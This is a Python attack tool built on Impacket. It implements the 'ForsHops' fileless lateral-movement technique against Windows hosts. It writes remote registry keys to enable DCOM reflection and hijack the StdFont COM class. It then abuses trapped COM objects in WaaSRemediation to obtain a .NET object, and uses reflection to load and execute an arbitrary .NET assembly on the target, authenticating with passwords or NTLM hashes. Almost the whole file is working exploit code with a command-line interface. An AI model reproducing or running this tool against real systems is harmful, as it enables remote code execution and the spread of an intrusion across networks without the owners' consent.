#!/usr/bin/env python3
"""
ForsHops-Pure: Pure Python Fileless Lateral Movement via Trapped COM Objects

This is a complete Python implementation of the ForsHops technique without
requiring any file uploads to the target.

Based on research by:
- James Forshaw (Google Project Zero) - Original trapped COM object bug class
- Dylan Tran & Jimmy Bayne (IBM X-Force Red) - ForsHops lateral movement

Flow:
1. Remote Registry: Setup .NET reflection keys + hijack StdFont
2. DCOM: Connect to WaaSRemediation
3. IDispatch::GetTypeInfo() -> ITypeInfo (trapped in server)
4. ITypeInfo::GetContainingTypeLib() -> ITypeLib
5. Enumerate ITypeLib to find stdole reference
6. Get ITypeInfo for StdFont (now hijacked to System.Object)
7. ITypeInfo::CreateInstance() -> System.Object instance
8. .NET Reflection: GetType() -> Type -> Assembly -> Load(byte[])
9. Execute loaded assembly

Requirements:
- Domain Admin or local admin on target
- Remote Registry service enabled
- WaaSMedicSvc service running (Windows 10/Server 2016+)

Author: Security Research
License: Educational purposes only
"""

import sys
import struct
import logging
import argparse
import time
from typing import Optional, Any

# Impacket imports
from impacket import uuid
from impacket.dcerpc.v5 import transport, rrp
from impacket.dcerpc.v5.ndr import NDRSTRUCT, NDRPOINTER, NDRCALL, NDRUniConformantArray
from impacket.dcerpc.v5.dtypes import DWORD, ULONG, LONG, USHORT, LPWSTR, NULL
from impacket.dcerpc.v5.dcomrt import (
    DCOMConnection, IRemUnknown2, INTERFACE,
    OBJREF, OBJREF_STANDARD, OBJREF_HANDLER, OBJREF_CUSTOM, OBJREF_EXTENDED,
    FLAGS_OBJREF_STANDARD, FLAGS_OBJREF_HANDLER, FLAGS_OBJREF_CUSTOM, FLAGS_OBJREF_EXTENDED,
    DCOMCALL, DCOMANSWER, PMInterfacePointer, MInterfacePointer
)
from impacket.dcerpc.v5.dcom.oaut import (
    IID_IDispatch, IDispatch, DISPPARAMS, VARIANT, VARENUM,
    DISPATCH_METHOD, DISPATCH_PROPERTYGET,
    string_to_bin, IID_NULL, checkNullString, LPOLESTR,
    ITypeInfo, BSTR
)
from impacket.smbconnection import SMBConnection

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    datefmt='%H:%M:%S'
)
logger = logging.getLogger(__name__)


# =============================================================================
# Constants
# =============================================================================

# WaaSRemediation COM Class
CLSID_WaaSRemediation = "72566E27-1ABB-4EB3-B4F0-EB431CB1CB32"

# StdFont COM Class (to be hijacked)
CLSID_StdFont = "0BE35203-8F91-11CE-9DE3-00AA004BB851"

# System.Object .NET COM Class
CLSID_SystemObject = "34050212-8AEB-416D-AB76-1E45521DB615"

# IIDs
IID_ITypeInfo = uuid.string_to_bin("00020401-0000-0000-C000-000000000046")
IID_ITypeLib = uuid.string_to_bin("00020402-0000-0000-C000-000000000046")
IID_IUnknown = uuid.string_to_bin("00000000-0000-0000-C000-000000000046")

# Registry paths
REG_DOTNET_FRAMEWORK = "SOFTWARE\\Microsoft\\.NETFramework"
REG_STDFONT_CLSID = "SOFTWARE\\Classes\\CLSID\\{0BE35203-8F91-11CE-9DE3-00AA004BB851}"

# Registry values
REG_VALUE_ALLOW_DCOM_REFLECTION = "AllowDCOMReflection"
REG_VALUE_ONLY_USE_LATEST_CLR = "OnlyUseLatestCLR"

# MEMBERID_NIL
MEMBERID_NIL = -1


# =============================================================================
# Extended ITypeInfo - Add missing methods
# =============================================================================

# ITypeInfo::GetRefTypeOfImplType (Opnum 8)
class ITypeInfo_Pakced_Flags(NDRSTRUCT):
    structure = (
        ('pakced_flags', '<L=0'),
    )

class ITypeInfo_GetRefTypeOfImplType(DCOMCALL):
    opnum = 8
    structure = (
        ('index', ULONG),
    )

class ITypeInfo_GetRefTypeOfImplTypeResponse(DCOMANSWER):
    structure = (
        ('pRefType', DWORD),
        ('ErrorCode', ULONG),
    )

# ITypeInfo::GetRefTypeInfo (Opnum 14)
class ITypeInfo_GetRefTypeInfo(DCOMCALL):
    opnum = 14
    structure = (
        ('hRefType', DWORD),
    )

class ITypeInfo_GetRefTypeInfoResponse(DCOMANSWER):
    structure = (
        ('ppTInfo', PMInterfacePointer),
        ('ErrorCode', ULONG),
    )

# ITypeInfo::GetContainingTypeLib (Opnum 18)
class ITypeInfo_GetContainingTypeLib(DCOMCALL):
    opnum = 18
    structure = (
    )

class ITypeInfo_GetContainingTypeLibResponse(DCOMANSWER):
    structure = (
        ('ppTLib', PMInterfacePointer),
        ('pIndex', ULONG),
        ('ErrorCode', ULONG),
    )

# ITypeInfo::CreateInstance (Opnum 16) - CRITICAL for ForsHops
class ITypeInfo_CreateInstance(DCOMCALL):
    opnum = 16
    structure = (
        ('pUnkOuter', PMInterfacePointer),
        ('riid', '16s'),
    )

class ITypeInfo_CreateInstanceResponse(DCOMANSWER):
    structure = (
        ('ppvObj', PMInterfacePointer),
        ('ErrorCode', ULONG),
    )


# =============================================================================
# ITypeLib Interface
# =============================================================================

# ITypeLib::QueryInterface
class ITypeLib_QueryInterface(DCOMCALL):
    opnum = 0
    structure = (
        ('riid', '16s'),
    )

class ITypeLib_QueryInterfaceResponse(DCOMANSWER):
    structure = (
        ('ppvObject', PMInterfacePointer),
        ('ErrorCode', ULONG),
    )

# ITypeLib::GetTypeInfoCount (Opnum 3)
class ITypeLib_GetTypeInfoCount(DCOMCALL):
    opnum = 3
    structure = (
    )

class ITypeLib_GetTypeInfoCountResponse(DCOMANSWER):
    structure = (
        ('pcTInfo', ULONG),
        ('ErrorCode', ULONG),
    )

# ITypeLib::GetTypeInfo (Opnum 4)
class ITypeLib_GetTypeInfo(DCOMCALL):
    opnum = 4
    structure = (
        ('index', ULONG),
    )

class ITypeLib_GetTypeInfoResponse(DCOMANSWER):
    structure = (
        ('ppTInfo', PMInterfacePointer),
        ('ErrorCode', ULONG),
    )

# ITypeLib::GetTypeInfoType (Opnum 5)
class ITypeLib_GetTypeInfoType(DCOMCALL):
    opnum = 5
    structure = (
        ('index', ULONG),
    )

class ITypeLib_GetTypeInfoTypeResponse(DCOMANSWER):
    structure = (
        ('pTKind', ULONG),
        ('ErrorCode', ULONG),
    )

# ITypeLib::GetDocumentation (Opnum 9)
class ITypeLib_GetDocumentation(DCOMCALL):
    opnum = 9
    structure = (
        ('index', LONG),
        ('refPtrFlags', ULONG),
    )

class ITypeLib_GetDocumentationResponse(DCOMANSWER):
    structure = (
        ('pBstrName', BSTR),
        ('pBstrDocString', BSTR),
        ('pdwHelpContext', ULONG),
        ('pBstrHelpFile', BSTR),
        ('ErrorCode', ULONG),
    )


# =============================================================================
# Extended ITypeInfo Class
# =============================================================================

class ITypeInfoEx(ITypeInfo):
    """Extended ITypeInfo with additional methods needed for ForsHops"""
    
    def GetRefTypeOfImplType(self, index):
        """Get reference type handle for implemented type"""
        request = ITypeInfo_GetRefTypeOfImplType()
        request['index'] = index
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return resp['pRefType']
    
    def GetRefTypeInfo(self, hRefType):
        """Get ITypeInfo for a reference type"""
        request = ITypeInfo_GetRefTypeInfo()
        request['hRefType'] = hRefType
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return ITypeInfoEx(INTERFACE(
            self.get_cinstance(),
            b''.join(resp['ppTInfo']['abData']),
            self.get_ipidRemUnknown(),
            target=self.get_target()
        ))
    
    def GetContainingTypeLib(self):
        """Get the containing type library - CRITICAL for ForsHops"""
        request = ITypeInfo_GetContainingTypeLib()
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return ITypeLib(INTERFACE(
            self.get_cinstance(),
            b''.join(resp['ppTLib']['abData']),
            self.get_ipidRemUnknown(),
            target=self.get_target()
        )), resp['pIndex']
    
    def CreateInstance(self, riid=None):
        """
        Create an instance of the coclass - CRITICAL for ForsHops
        
        This is what lets us instantiate the hijacked StdFont
        which is now redirected to System.Object
        """
        if riid is None:
            riid = IID_IDispatch
            
        request = ITypeInfo_CreateInstance()
        # pUnkOuter = NULL for normal creation
        request['pUnkOuter'] = MInterfacePointer()
        request['pUnkOuter']['ulCntData'] = 0
        request['pUnkOuter']['abData'] = b''
        request['riid'] = riid
        
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return IDispatch(INTERFACE(
            self.get_cinstance(),
            b''.join(resp['ppvObj']['abData']),
            self.get_ipidRemUnknown(),
            target=self.get_target()
        ))


# =============================================================================
# ITypeLib Class
# =============================================================================

class ITypeLib(IRemUnknown2):
    """ITypeLib interface for type library enumeration"""
    
    def __init__(self, interface):
        IRemUnknown2.__init__(self, interface)
        self._iid = IID_ITypeLib
        
    def GetTypeInfoCount(self):
        """Get number of type infos in library"""
        request = ITypeLib_GetTypeInfoCount()
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return resp['pcTInfo']
    
    def GetTypeInfo(self, index):
        """Get ITypeInfo by index"""
        request = ITypeLib_GetTypeInfo()
        request['index'] = index
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return ITypeInfoEx(INTERFACE(
            self.get_cinstance(),
            b''.join(resp['ppTInfo']['abData']),
            self.get_ipidRemUnknown(),
            target=self.get_target()
        ))
    
    def GetTypeInfoType(self, index):
        """Get type kind for type info at index"""
        request = ITypeLib_GetTypeInfoType()
        request['index'] = index
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return resp['pTKind']
    
    def GetDocumentation(self, index, refPtrFlags=15):
        """Get documentation (name) for type at index"""
        request = ITypeLib_GetDocumentation()
        request['index'] = index
        request['refPtrFlags'] = refPtrFlags
        resp = self.request(request, iid=self._iid, uuid=self.get_iPid())
        return resp


# =============================================================================
# Remote Registry Operations
# =============================================================================

class RemoteRegistry:
    """Handle remote registry operations"""
    
    def __init__(self, target: str, username: str, password: str, 
                 domain: str = '', lmhash: str = '', nthash: str = ''):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = lmhash
        self.nthash = nthash
        self.dce = None
        
    def connect(self) -> bool:
        try:
            logger.info("Connecting to Remote Registry...")
            string_binding = r'ncacn_np:{}[\pipe\winreg]'.format(self.target)
            rpc_transport = transport.DCERPCTransportFactory(string_binding)
            
            if hasattr(rpc_transport, 'set_credentials'):
                rpc_transport.set_credentials(
                    self.username, self.password, self.domain,
                    self.lmhash, self.nthash
                )
                
            self.dce = rpc_transport.get_dce_rpc()
            self.dce.connect()
            self.dce.bind(rrp.MSRPC_UUID_RRP)
            logger.info("[+] Connected to Remote Registry")
            return True
        except Exception as e:
            logger.error("[-] Remote Registry connection failed: " + str(e))
            return False
            
    def disconnect(self):
        if self.dce:
            try:
                self.dce.disconnect()
            except:
                pass
                
    def open_key(self, hive, subkey, create=False):
        try:
            if hive == rrp.HKEY_LOCAL_MACHINE:
                resp = rrp.hOpenLocalMachine(self.dce)
            else:
                return None
            hKey = resp['phKey']
            
            try:
                resp = rrp.hBaseRegOpenKey(self.dce, hKey, subkey,
                                           samDesired=rrp.KEY_ALL_ACCESS)
                return resp['phkResult']
            except:
                if create:
                    resp = rrp.hBaseRegCreateKey(self.dce, hKey, subkey)
                    return resp['phkResult']
                raise
        except Exception as e:
            logger.debug("Failed to open key: " + str(e))
            return None
            
    def set_dword(self, key, name, value):
        try:
            data = struct.pack('<I', value)
            rrp.hBaseRegSetValue(self.dce, key, name, rrp.REG_DWORD, data)
            return True
        except Exception as e:
            logger.error("Failed to set DWORD: " + str(e))
            return False
            
    def set_string(self, key, name, value):
        try:
            data = (value + '\x00').encode('utf-16-le')
            rrp.hBaseRegSetValue(self.dce, key, name, rrp.REG_SZ, data)
            return True
        except Exception as e:
            logger.error("Failed to set string: " + str(e))
            return False
            
    def delete_value(self, key, name):
        try:
            rrp.hBaseRegDeleteValue(self.dce, key, name)
            return True
        except:
            return False
            
    def delete_key(self, hive, subkey):
        try:
            if hive == rrp.HKEY_LOCAL_MACHINE:
                resp = rrp.hOpenLocalMachine(self.dce)
            else:
                return False
            hKey = resp['phKey']
            rrp.hBaseRegDeleteKey(self.dce, hKey, subkey)
            return True
        except:
            return False
            
    def setup_forshops(self) -> bool:
        """Setup registry for ForsHops attack"""
        logger.info("[*] Setting up registry keys...")
        
        # Setup .NET reflection
        key = self.open_key(rrp.HKEY_LOCAL_MACHINE, REG_DOTNET_FRAMEWORK, create=True)
        if not key:
            return False
            
        logger.info("    AllowDCOMReflection = 1")
        if not self.set_dword(key, REG_VALUE_ALLOW_DCOM_REFLECTION, 1):
            return False
            
        logger.info("    OnlyUseLatestCLR = 1")
        if not self.set_dword(key, REG_VALUE_ONLY_USE_LATEST_CLR, 1):
            return False
            
        # Hijack StdFont
        treat_as = REG_STDFONT_CLSID + "\\TreatAs"
        key = self.open_key(rrp.HKEY_LOCAL_MACHINE, treat_as, create=True)
        if not key:
            return False
            
        clsid = "{" + CLSID_SystemObject + "}"
        logger.info("    StdFont TreatAs -> " + clsid)
        if not self.set_string(key, "", clsid):
            return False
            
        logger.info("[+] Registry setup complete")
        return True
        
    def cleanup(self):
        """Remove registry changes"""
        logger.info("[*] Cleaning up registry...")
        
        treat_as = REG_STDFONT_CLSID + "\\TreatAs"
        self.delete_key(rrp.HKEY_LOCAL_MACHINE, treat_as)
        
        key = self.open_key(rrp.HKEY_LOCAL_MACHINE, REG_DOTNET_FRAMEWORK)
        if key:
            self.delete_value(key, REG_VALUE_ALLOW_DCOM_REFLECTION)
            self.delete_value(key, REG_VALUE_ONLY_USE_LATEST_CLR)
            
        logger.info("[+] Cleanup done")


# =============================================================================
# SAFEARRAY Construction
# =============================================================================

def build_safearray_bytes(data: bytes) -> bytes:
    """Build SAFEARRAY(VT_UI1) for byte array"""
    length = len(data)
    
    # SAFEARRAY structure
    sa = struct.pack('<H', 1)          # cDims
    sa += struct.pack('<H', 0x0080)    # fFeatures (FADF_HAVEVARTYPE)
    sa += struct.pack('<I', 1)         # cbElements
    sa += struct.pack('<I', 0)         # cLocks
    sa += struct.pack('<I', length)    # rgsabound[0].cElements
    sa += struct.pack('<i', 0)         # rgsabound[0].lLbound
    # Data follows the header
    
    return sa, data


def create_variant_bytearray(data: bytes) -> VARIANT:
    """Create VARIANT containing byte array"""
    var = VARIANT(None, False)
    var['clSize'] = 5
    var['vt'] = VARENUM.VT_ARRAY | VARENUM.VT_UI1
    var['_varUnion']['tag'] = VARENUM.VT_ARRAY | VARENUM.VT_UI1
    
    # Build the SAFEARRAY data
    sa_header, sa_data = build_safearray_bytes(data)
    var['_varUnion']['parray'] = sa_header + sa_data
    
    return var


# =============================================================================
# ForsHops Pure Python Implementation  
# =============================================================================

class ForsHopsPure:
    """
    Pure Python ForsHops - No file uploads required
    
    This implements the full trapped COM object technique in Python.
    """
    
    def __init__(self, target: str, username: str, password: str,
                 domain: str = '', hashes: str = None):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = ''
        self.nthash = ''
        
        if hashes:
            parts = hashes.split(':')
            if len(parts) == 2:
                self.lmhash, self.nthash = parts
            else:
                self.nthash = hashes
                
        self.dcom = None
        self.registry = None
        
    def getInterface(self, interface, resp):
        """Extract interface from DCOM response"""
        objRefType = OBJREF(b''.join(resp))['flags']
        
        if objRefType == FLAGS_OBJREF_CUSTOM:
            objRef = OBJREF_CUSTOM(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_HANDLER:
            objRef = OBJREF_HANDLER(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_STANDARD:
            objRef = OBJREF_STANDARD(b''.join(resp))
        elif objRefType == FLAGS_OBJREF_EXTENDED:
            objRef = OBJREF_EXTENDED(b''.join(resp))
        else:
            raise Exception("Unknown OBJREF type: 0x%x" % objRefType)
            
        return INTERFACE(
            interface.get_cinstance(),
            None,
            interface.get_ipidRemUnknown(),
            objRef['std']['ipid'],
            oxid=objRef['std']['oxid'],
            oid=objRef['std']['oxid'],
            target=interface.get_target()
        )
        
    def execute(self, assembly_bytes: bytes) -> bool:
        """
        Execute .NET assembly via trapped COM objects
        
        This is the main attack flow - entirely fileless!
        """
        logger.info("=" * 60)
        logger.info("ForsHops Pure Python - Fileless Lateral Movement")
        logger.info("=" * 60)
        logger.info("Assembly size: %d bytes" % len(assembly_bytes))
        
        # Phase 1: Setup registry
        logger.info("\n[Phase 1] Registry Setup")
        logger.info("-" * 40)
        
        self.registry = RemoteRegistry(
            self.target, self.username, self.password,
            self.domain, self.lmhash, self.nthash
        )
        
        if not self.registry.connect():
            return False
            
        if not self.registry.setup_forshops():
            self.registry.cleanup()
            self.registry.disconnect()
            return False
            
        time.sleep(2)  # Let registry changes propagate
        
        # Phase 2: DCOM Connection
        logger.info("\n[Phase 2] DCOM Connection")
        logger.info("-" * 40)
        
        try:
            logger.info("[*] Connecting to target...")
            self.dcom = DCOMConnection(
                self.target, self.username, self.password,
                self.domain, self.lmhash, self.nthash
            )
            logger.info("[+] DCOM connected")
            
            # Phase 3: Instantiate WaaSRemediation
            logger.info("\n[Phase 3] Instantiate WaaSRemediation")
            logger.info("-" * 40)
            
            logger.info("[*] Creating WaaSRemediation instance...")
            iInterface = self.dcom.CoCreateInstanceEx(
                string_to_bin(CLSID_WaaSRemediation),
                IID_IDispatch
            )
            iDispatch = IDispatch(iInterface)
            logger.info("[+] Got IDispatch for WaaSRemediation")
            
            # Phase 4: Get ITypeInfo (trapped in server!)
            logger.info("\n[Phase 4] Get Trapped ITypeInfo")
            logger.info("-" * 40)
            
            logger.info("[*] Calling GetTypeInfo()...")
            iTypeInfo = iDispatch.GetTypeInfo()
            # Wrap in our extended class
            iTypeInfo = ITypeInfoEx(INTERFACE(
                iTypeInfo.get_cinstance(),
                None,
                iTypeInfo.get_ipidRemUnknown(),
                iTypeInfo.get_iPid(),
                target=iTypeInfo.get_target()
            ))
            logger.info("[+] Got ITypeInfo (trapped in server)")
            
            # Phase 5: Get containing type library
            logger.info("\n[Phase 5] Get Type Library")
            logger.info("-" * 40)
            
            logger.info("[*] Calling GetContainingTypeLib()...")
            iTypeLib, index = iTypeInfo.GetContainingTypeLib()
            logger.info("[+] Got ITypeLib")
            
            # Phase 6: Find stdole reference and StdFont
            logger.info("\n[Phase 6] Find StdFont in Type Library")
            logger.info("-" * 40)
            
            count = iTypeLib.GetTypeInfoCount()
            logger.info("[*] Type library has %d types" % count)
            
            stdfont_typeinfo = None
            
            for i in range(count):
                try:
                    doc = iTypeLib.GetDocumentation(i)
                    name = doc['pBstrName']['asData'] if doc['pBstrName']['asData'] else ""
                    logger.debug("  Type %d: %s" % (i, name))
                    
                    if 'StdFont' in name or 'Font' in name:
                        logger.info("[*] Found: %s at index %d" % (name, i))
                        stdfont_typeinfo = iTypeLib.GetTypeInfo(i)
                        break
                except Exception as e:
                    logger.debug("  Type %d: error - %s" % (i, str(e)))
                    continue
                    
            if not stdfont_typeinfo:
                # Try to get it via reference types
                logger.info("[*] Searching via reference types...")
                typeattr = iTypeInfo.GetTypeAttr()
                cImplTypes = typeattr['ppTypeAttr']['cImplTypes']
                logger.info("[*] %d implemented types" % cImplTypes)
                
                for i in range(cImplTypes):
                    try:
                        hRefType = iTypeInfo.GetRefTypeOfImplType(i)
                        refTypeInfo = iTypeInfo.GetRefTypeInfo(hRefType)
                        doc = refTypeInfo.GetDocumentation(MEMBERID_NIL)
                        name = doc['pBstrName']['asData'] if doc['pBstrName']['asData'] else ""
                        logger.info("  RefType %d: %s" % (i, name))
                        
                        if 'StdFont' in name:
                            stdfont_typeinfo = refTypeInfo
                            break
                    except Exception as e:
                        logger.debug("  RefType %d: error - %s" % (i, str(e)))
                        
            # Phase 7: CreateInstance on StdFont (now System.Object!)
            logger.info("\n[Phase 7] CreateInstance (System.Object)")
            logger.info("-" * 40)
            
            if stdfont_typeinfo:
                logger.info("[*] Calling CreateInstance() on hijacked StdFont...")
                try:
                    dotNetObject = stdfont_typeinfo.CreateInstance(IID_IDispatch)
                    logger.info("[+] Got System.Object instance!")
                except Exception as e:
                    logger.error("[-] CreateInstance failed: " + str(e))
                    raise
            else:
                logger.error("[-] Could not find StdFont type")
                raise Exception("StdFont not found")
                
            # Phase 8: .NET Reflection to load assembly
            logger.info("\n[Phase 8] .NET Reflection -> Assembly.Load")
            logger.info("-" * 40)
            
            success = self._do_reflection(dotNetObject, assembly_bytes)
            
            return success
            
        except Exception as e:
            logger.error("[-] Execution failed: " + str(e))
            import traceback
            traceback.print_exc()
            return False
            
        finally:
            # Cleanup
            logger.info("\n[Phase 9] Cleanup")
            logger.info("-" * 40)
            if self.registry:
                self.registry.cleanup()
                self.registry.disconnect()
            if self.dcom:
                try:
                    self.dcom.disconnect()
                except:
                    pass
                    
    def _do_reflection(self, dotNetObject: IDispatch, assembly_bytes: bytes) -> bool:
        """
        Perform .NET reflection to load and execute assembly
        
        Flow:
        1. obj.GetType() -> Type
        2. Type.Assembly -> Assembly  
        3. Assembly.GetType("System.Reflection.Assembly") -> Type
        4. Type.GetMethod("Load") -> MethodInfo
        5. MethodInfo.Invoke(null, [byte[]]) -> loaded Assembly
        6. loadedAssembly.EntryPoint.Invoke(null, null)
        """
        logger.info("[*] Starting .NET reflection chain...")
        
        try:
            # Step 1: Call GetType() on System.Object
            logger.info("    [1] GetType()...")
            dispParams = DISPPARAMS(None, False)
            dispParams['rgvarg'] = NULL
            dispParams['rgdispidNamedArgs'] = NULL
            dispParams['cArgs'] = 0
            dispParams['cNamedArgs'] = 0
            
            # Get DISPID for GetType (usually 0 for default method or need to look up)
            try:
                ids = dotNetObject.GetIDsOfNames(('GetType',))
                gettype_id = ids[0]
            except:
                # Try common DISPIDs
                gettype_id = 0
                
            logger.info("    GetType DISPID: %d" % gettype_id)
            
            resp = dotNetObject.Invoke(gettype_id, 0x409, DISPATCH_METHOD, dispParams, 0, [], [])
            
            # Get the Type object from response
            typeObj = IDispatch(self.getInterface(dotNetObject, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
            logger.info("    [+] Got Type object")
            
            # Step 2: Get Assembly property
            logger.info("    [2] Get Assembly property...")
            ids = typeObj.GetIDsOfNames(('Assembly',))
            resp = typeObj.Invoke(ids[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
            
            assemblyObj = IDispatch(self.getInterface(typeObj, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
            logger.info("    [+] Got Assembly object")
            
            # Step 3: Get Assembly.Load method
            # This is the tricky part - we need to call a static method
            logger.info("    [3] Calling Assembly.Load(byte[])...")
            
            # Create VARIANT with byte array
            byteArrayVar = create_variant_bytearray(assembly_bytes)
            
            # Build dispparams with byte array argument
            loadParams = DISPPARAMS(None, False)
            loadParams['rgvarg'] = NULL
            loadParams['rgdispidNamedArgs'] = NULL
            loadParams['cArgs'] = 1
            loadParams['cNamedArgs'] = 0
            loadParams['rgvarg'].append(byteArrayVar)
            
            # Find Load method
            ids = assemblyObj.GetIDsOfNames(('Load',))
            
            resp = assemblyObj.Invoke(ids[0], 0x409, DISPATCH_METHOD, loadParams, 0, [], [])
            
            loadedAssembly = IDispatch(self.getInterface(assemblyObj, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
            logger.info("    [+] Assembly loaded!")
            
            # Step 4: Get EntryPoint and invoke
            logger.info("    [4] Calling EntryPoint.Invoke()...")
            
            ids = loadedAssembly.GetIDsOfNames(('EntryPoint',))
            resp = loadedAssembly.Invoke(ids[0], 0x409, DISPATCH_PROPERTYGET, dispParams, 0, [], [])
            
            entryPoint = IDispatch(self.getInterface(loadedAssembly, resp['pVarResult']['_varUnion']['pdispVal']['abData']))
            
            # Call Invoke(null, null)
            ids = entryPoint.GetIDsOfNames(('Invoke',))
            
            # Create null variants for parameters
            nullVar1 = VARIANT(None, False)
            nullVar1['vt'] = VARENUM.VT_NULL
            nullVar1['_varUnion']['tag'] = VARENUM.VT_NULL
            
            nullVar2 = VARIANT(None, False)  
            nullVar2['vt'] = VARENUM.VT_NULL
            nullVar2['_varUnion']['tag'] = VARENUM.VT_NULL
            
            invokeParams = DISPPARAMS(None, False)
            invokeParams['rgvarg'] = NULL
            invokeParams['rgdispidNamedArgs'] = NULL
            invokeParams['cArgs'] = 2
            invokeParams['cNamedArgs'] = 0
            invokeParams['rgvarg'].append(nullVar2)  # args (null)
            invokeParams['rgvarg'].append(nullVar1)  # obj (null for static)
            
            entryPoint.Invoke(ids[0], 0x409, DISPATCH_METHOD, invokeParams, 0, [], [])
            
            logger.info("[+] Assembly executed successfully!")
            return True
            
        except Exception as e:
            logger.error("[-] Reflection failed: " + str(e))
            import traceback
            traceback.print_exc()
            return False


# =============================================================================
# Main
# =============================================================================

def main():
    banner = """
    ╔═══════════════════════════════════════════════════════════════════╗
    ║     ForsHops Pure Python - Fileless Lateral Movement              ║
    ║                                                                   ║
    ║  No file uploads - Pure DCOM + Registry manipulation              ║
    ║  Based on James Forshaw & IBM X-Force Red research                ║
    ╚═══════════════════════════════════════════════════════════════════╝
    """
    print(banner)
    
    parser = argparse.ArgumentParser(
        description='ForsHops Pure Python - Fileless Lateral Movement'
    )
    parser.add_argument('target', help='Target IP/hostname')
    parser.add_argument('-d', '--domain', default='', help='Domain')
    parser.add_argument('-u', '--username', required=True, help='Username')
    parser.add_argument('-p', '--password', default='', help='Password')
    parser.add_argument('-H', '--hashes', help='NTLM hashes (lmhash:nthash)')
    parser.add_argument('-a', '--assembly', required=True, help='.NET EXE to execute')
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    parser.add_argument('--setup-only', action='store_true', help='Only setup registry')
    parser.add_argument('--cleanup', action='store_true', help='Cleanup registry')
    
    args = parser.parse_args()
    
    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)
        
    # Parse hashes
    lmhash = ''
    nthash = ''
    if args.hashes:
        parts = args.hashes.split(':')
        if len(parts) == 2:
            lmhash, nthash = parts
        else:
            nthash = args.hashes
            
    # Cleanup mode
    if args.cleanup:
        reg = RemoteRegistry(args.target, args.username, args.password,
                            args.domain, lmhash, nthash)
        if reg.connect():
            reg.cleanup()
            reg.disconnect()
        sys.exit(0)
        
    # Setup only mode
    if args.setup_only:
        reg = RemoteRegistry(args.target, args.username, args.password,
                            args.domain, lmhash, nthash)
        if reg.connect():
            if reg.setup_forshops():
                logger.info("[+] Registry setup complete")
            reg.disconnect()
        sys.exit(0)
        
    # Read assembly
    try:
        with open(args.assembly, 'rb') as f:
            assembly_bytes = f.read()
    except Exception as e:
        logger.error("[-] Failed to read assembly: " + str(e))
        sys.exit(1)
        
    # Execute
    forshops = ForsHopsPure(
        args.target, args.username, args.password,
        args.domain, args.hashes
    )
    
    success = forshops.execute(assembly_bytes)
    sys.exit(0 if success else 1)


if __name__ == '__main__':
    main()